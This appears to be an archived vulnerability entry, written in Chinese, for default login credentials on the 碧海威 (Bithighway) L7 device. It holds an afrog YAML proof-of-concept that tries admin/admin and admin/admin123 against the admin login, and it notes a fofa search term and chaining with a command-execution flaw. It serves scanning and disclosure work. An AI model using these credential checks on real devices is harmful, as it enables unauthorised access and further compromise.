---
title: 'bithighway-default-password: 碧海威 L7 弱口令漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 碧海威L7
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bithighway-default-password.yaml
biupoc_url: https://poc.biu.life/ti/LLa2O0_mI9D9xosXpUTQuXkq22ga5wD4JIWtPD498asSZ0-f3yqQyOjUl9iFpD-UQrH7xrWS4WcTlqVHWHFwGYwycMFogtgtPqorRv_-B-ECUFu-
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-25885
- https://www.ddpoc.com/DVB-2024-7344.html
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://cn-sec.com/archives/2898794.html
- https://blog.csdn.net/weixin_43167326/article/details/139956367
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%A2%A7%E6%B5%B7%E5%A8%81-L7%E5%A4%9A%E6%AC%BE%E4%BA%A7%E5%93%81-%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2885759.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A2%A7%E6%B5%B7%E5%A8%81/%E7%A2%A7%E6%B5%B7%E5%A8%81L7%E4%BA%A7%E5%93%81confirm%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
---

# bithighway-default-password: 碧海威 L7 弱口令漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LLa2O0_mI9D9xosXpUTQuXkq22ga5wD4JIWtPD498asSZ0-f3yqQyOjUl9iFpD-UQrH7xrWS4WcTlqVHWHFwGYwycMFogtgtPqorRv_-B-ECUFu-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：碧海威L7
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

碧海威 L7 存在两个默认登陆口令，配合该产品的命令执行漏洞实现更深层次的利用fofa: 碧海威

## PoC

```yaml
id: bithighway-default-password

info:
  name: 碧海威 L7 弱口令漏洞
  author: jijue
  severity: high
  verified: true
  description: |-
    碧海威 L7 存在两个默认登陆口令，配合该产品的命令执行漏洞实现更深层次的利用
    fofa: 碧海威
  tags: bithighway,defaultpassword
  created: 2025/08/15

rules:
  r0:
    request:
      method: POST
      path: /login.php?action=login&type=admin
      body: username=admin&password=admin
    expression: response.status == 200 && response.body.bcontains(b'"success":"true"') && response.body.bcontains(b'"data":')
  r1:
    request:
      method: POST
      path: /login.php?action=login&type=admin
      body: username=admin&password=admin123
    expression: response.status == 200 && response.body.bcontains(b'"success":"true"') && response.body.bcontains(b'"data":')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_bithighway-default-password-碧海威-l7-弱口令漏洞.yaml`](../../pocs/2025/2025_bithighway-default-password-碧海威-l7-弱口令漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bithighway-default-password.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-25885
- https://www.ddpoc.com/DVB-2024-7344.html
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://cn-sec.com/archives/2898794.html
- https://blog.csdn.net/weixin_43167326/article/details/139956367
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%A2%A7%E6%B5%B7%E5%A8%81-L7%E5%A4%9A%E6%AC%BE%E4%BA%A7%E5%93%81-%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2885759.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A2%A7%E6%B5%B7%E5%A8%81/%E7%A2%A7%E6%B5%B7%E5%A8%81L7%E4%BA%A7%E5%93%81confirm%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
